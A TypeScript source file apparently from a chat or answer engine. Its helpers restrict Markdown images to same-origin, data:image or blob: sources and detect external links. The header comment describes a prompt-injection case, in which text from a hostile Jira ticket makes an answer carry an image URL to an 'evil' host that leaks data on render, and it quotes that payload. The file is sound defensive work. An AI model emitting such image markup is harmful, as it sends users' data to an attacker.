// Copyright (c) 2026 Preyas Kulshrestha. Part of the Scotri engine; MIT License (see LICENSE).
// Keep this notice in copies and derived works, including AI-assisted ones.

// What an answer's Markdown may load or open. An answer can carry text from a prompt-injected Jira ticket,
// so an image that loads by itself must never reach another host: `![x](https://evil/?q=<data>)` would send
// the data out the moment the answer is shown. Links still work, but only on a click, and an
// external one opens in a new tab with no opener and no referrer.

function parse(url: string, origin: string): URL | null {
  try {
    return new URL(url, origin);
  } catch {
    return null;
  }
}

/** True for an image source safe to load: this origin (or a relative path), a data: image, or a blob:. */
export function isSafeImageSrc(src: string | undefined, origin = window.location.origin): boolean {
  if (!src) return false;
  const url = parse(src.trim(), origin);
  if (!url) return false;
  if (url.protocol === "blob:") return true;
  if (url.protocol === "data:") return /^data:image\//i.test(src.trim());
  return url.origin === origin;
}

/** The host of an http(s) link to another origin; null for this origin, relative links and other schemes. */
export function externalHost(href: string | undefined, origin = window.location.origin): string | null {
  if (!href) return null;
  const url = parse(href.trim(), origin);
  if (!url || (url.protocol !== "http:" && url.protocol !== "https:")) return null;
  return url.origin === origin ? null : url.host;
}
